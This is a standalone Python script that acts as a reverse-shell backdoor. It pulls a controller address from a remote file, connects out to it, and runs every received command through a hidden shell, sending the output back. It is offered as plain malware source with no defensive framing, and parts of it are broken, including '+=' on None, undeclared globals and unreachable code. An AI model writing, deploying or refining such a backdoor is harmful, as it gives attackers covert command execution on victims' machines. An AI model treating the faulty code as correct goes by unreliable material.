import socket
import subprocess
import time
import requests


url = "https://example.com/p_i.txt"   # public ip
ip = None
port = None

client = socket.socket(socket.AF_INET,socket.SOCK_STREAM)

def cmd(command,client):
    result = subprocess.run(command,shell=True,capture_output=True,text=True,creationflags=subprocess.CREATE_NO_WINDOW)
    client.sendall(result.stdout.encode())


def status():
    while True:
        try:
            # example:     127.0.0.1:5000
            res = requests.get(url)
            p_i = res.text
            ip += p_i.split(":")[0]
            port += p_i.split(":")[1]
            if ip is not None and port is not None:
                break
        except ConnectionError:
            return
        except:
            return  



        sock = socket.socket(socket.AF_INET,socket.SOCK_STREAM)

        sock.settimeout(2)

        result = sock.connect_ex((ip,port))
        sock.close()
        # time.sleep(2)
        if result == 0:
            break




def main():
    while True:
        status()
        while True:
            try:
                client.connect((ip,port))
                client.sendall(b"the client is connected")
                data = client.recv(5000)
                while True:
                    command = client.recv(5000)
                    cmd(command.decode(),client)
            except ConnectionAbortedError as e:
                print(f"Error : {e}")
            except ConnectionResetError:
                break


if __name__ == "__main__":
    main()